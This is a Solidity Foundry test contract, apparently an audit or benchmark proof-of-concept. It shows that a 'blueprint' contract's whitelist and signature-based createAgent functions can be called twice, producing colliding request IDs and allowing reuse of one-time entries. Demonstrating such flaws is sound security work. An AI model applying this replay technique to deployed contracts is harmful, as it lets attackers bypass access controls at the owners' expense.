// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L13_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal user1;
    address internal signer;
    uint256 internal constant TOKEN1 = 1;
    uint256 internal constant TOKEN2 = 2;
    bytes32 internal constant PID2 = bytes32(uint256(0x5678));

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        user1 = address(0xBEEF);
        blueprint.addWhitelistAddress(user1);
        nft.mint(user1, TOKEN1);

        signer = vm.addr(0xA11CE);
        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, TOKEN2);
    }

    function _trySecondWhitelist() private returns (bool ok, bytes32 req2) {
        vm.prank(user1);
        (ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
                projectId,
                "base64Proposal",
                address(0),
                "serverURL",
                TOKEN1
            )
        );
        if (ok) req2 = abi.decode(ret, (bytes32));
    }

    function _trySecondSig(bytes memory sig) private returns (bool ok, bytes32 req2) {
        vm.prank(signer);
        (ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
                PID2,
                "base64Proposal2",
                address(0),
                "serverURL2",
                TOKEN2,
                sig
            )
        );
        if (ok) req2 = abi.decode(ret, (bytes32));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setup();

        vm.prank(user1);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(
            projectId, "base64Proposal", address(0), "serverURL", TOKEN1
        );

        (bool ok1, bytes32 req1b) = _trySecondWhitelist();
        assertTrue(ok1, "second whitelist createAgent did not succeed");
        assertEq(req1b, req1, "requestID did not collide");

        (bytes memory sig, ) = generateSignature(PID2, "base64Proposal2", "serverURL2");

        vm.prank(signer);
        bytes32 req2 = blueprint.createAgentWithWhitelistUsersWithSig(
            PID2, "base64Proposal2", address(0), "serverURL2", TOKEN2, sig
        );

        (bool ok2, bytes32 req2b) = _trySecondSig(sig);
        assertTrue(ok2, "second sig createAgent did not succeed");
        assertEq(req2b, req2, "sig requestID did not collide");
    }
}
